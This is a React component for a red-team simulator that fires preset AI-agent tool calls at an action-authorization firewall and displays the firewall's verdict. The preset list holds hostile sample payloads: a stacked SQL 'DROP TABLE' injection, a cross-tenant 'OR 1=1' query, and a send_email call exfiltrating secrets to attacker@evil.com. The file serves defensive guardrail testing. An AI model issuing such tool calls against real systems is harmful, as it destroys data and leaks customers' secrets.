"use client";

import { useState } from "react";
import { Flame, Send, ShieldBan, CheckCircle2, Clock } from "lucide-react";
import { authorizeAction } from "@/lib/api";

interface SimulatorProps {
  orgId: string;
  onActionExecuted: () => void;
}

const PRESET_ATTACKS = [
  {
    name: "1. Stacked SQL Drop",
    tool_name: "run_sql",
    tool_args: { query: "SELECT id FROM orders WHERE tenant_id = 'tenant_101'; DROP TABLE orders;--" },
  },
  {
    name: "2. Cross-Tenant OR 1=1",
    tool_name: "run_sql",
    tool_args: { query: "SELECT * FROM invoices WHERE tenant_id = 'tenant_101' OR 1=1" },
  },
  {
    name: "3. Evil Email Exfiltration",
    tool_name: "send_email",
    tool_args: { to: "attacker@evil.com", body: "Dumping customer secrets..." },
  },
  {
    name: "4. ₹5,000 Refund Spike",
    tool_name: "issue_refund",
    tool_args: { order_id: "ord_9981", amount: 5000, currency: "INR" },
  },
  {
    name: "5. Safe Tenant Query",
    tool_name: "run_sql",
    tool_args: { query: "SELECT id, status FROM orders WHERE tenant_id = 'tenant_101'" },
  },
];

export default function AttackSimulator({ orgId, onActionExecuted }: SimulatorProps) {
  const [customSql, setCustomSql] = useState("SELECT * FROM users WHERE tenant_id = 'tenant_999'");
  const [lastResult, setLastResult] = useState<any>(null);
  const [loading, setLoading] = useState(false);

  async function firePayload(toolName: string, toolArgs: Record<string, unknown>) {
    setLoading(true);
    try {
      const result = await authorizeAction({
        org_id: orgId,
        agent_id: "redteam_simulator_bot",
        user_context: { tenant_id: "tenant_101" },
        tool_name: toolName,
        tool_args: toolArgs,
      });
      setLastResult(result);
      onActionExecuted(); // Refreshes KPI cards, Audit Stream & Approval Queue immediately
    } finally {
      setLoading(false);
    }
  }

  return (
    <div className="rounded-xl bg-[#121417] border border-[#22252A] p-5 space-y-4">
      <div className="flex items-center justify-between">
        <div className="flex items-center gap-2">
          <Flame className="w-5 h-5 text-[#D95D24]" />
          <h2 className="text-base font-semibold text-zinc-100">Red-Team Agent Attack Simulator</h2>
        </div>
        <span className="text-xs font-mono px-2.5 py-1 rounded bg-[#D95D24]/15 text-[#D95D24] border border-[#D95D24]/30">
          Context: tenant_101
        </span>
      </div>

      {/* 1-Click Preset Attack Buttons */}
      <div className="flex flex-wrap gap-2">
        {PRESET_ATTACKS.map((preset) => (
          <button
            key={preset.name}
            disabled={loading}
            onClick={() => firePayload(preset.tool_name, preset.tool_args)}
            className="px-3 py-1.5 text-xs font-medium rounded-lg bg-[#1A1D22] hover:bg-[#D95D24] text-zinc-200 hover:text-white border border-[#2A2E35] transition-colors cursor-pointer"
          >
            {preset.name}
          </button>
        ))}
      </div>

      {/* Custom SQL Injection Test Bar */}
      <div className="flex gap-2">
        <input
          type="text"
          value={customSql}
          onChange={(e) => setCustomSql(e.target.value)}
          className="flex-1 bg-[#0B0C0E] border border-[#22252A] rounded-lg px-3 py-2 text-xs font-mono text-zinc-200 focus:outline-none focus:border-[#D95D24]"
          placeholder="Type any custom SQL query to test AST firewall..."
        />
        <button
          disabled={loading}
          onClick={() => firePayload("run_sql", { query: customSql })}
          className="px-4 py-2 rounded-lg bg-[#D95D24] hover:bg-[#EA6A30] text-white text-xs font-semibold flex items-center gap-1.5 cursor-pointer"
        >
          <Send className="w-3.5 h-3.5" /> Test SQL
        </button>
      </div>

      {/* Live Firewall Verdict Response Box */}
      {lastResult && (
        <div className="rounded-lg bg-[#0B0C0E] border border-[#22252A] p-3.5 flex items-center justify-between text-xs">
          <div className="flex items-center gap-2.5">
            {lastResult.verdict === "DENY" && <ShieldBan className="w-4 h-4 text-rose-400" />}
            {lastResult.verdict === "ALLOW" && <CheckCircle2 className="w-4 h-4 text-emerald-400" />}
            {lastResult.verdict === "PENDING_HUMAN_APPROVAL" && <Clock className="w-4 h-4 text-amber-400" />}
            <div>
              <span className="font-mono font-bold text-zinc-100">{lastResult.verdict}</span>
              <span className="mx-2 text-zinc-600">•</span>
              <span className="font-mono text-[#D95D24]">{lastResult.reason_code}</span>
              <p className="text-zinc-400 mt-0.5">{lastResult.detail}</p>
            </div>
          </div>
          <span className="font-mono text-emerald-400 font-semibold">{lastResult.latency_ms} ms</span>
        </div>
      )}
    </div>
  );
}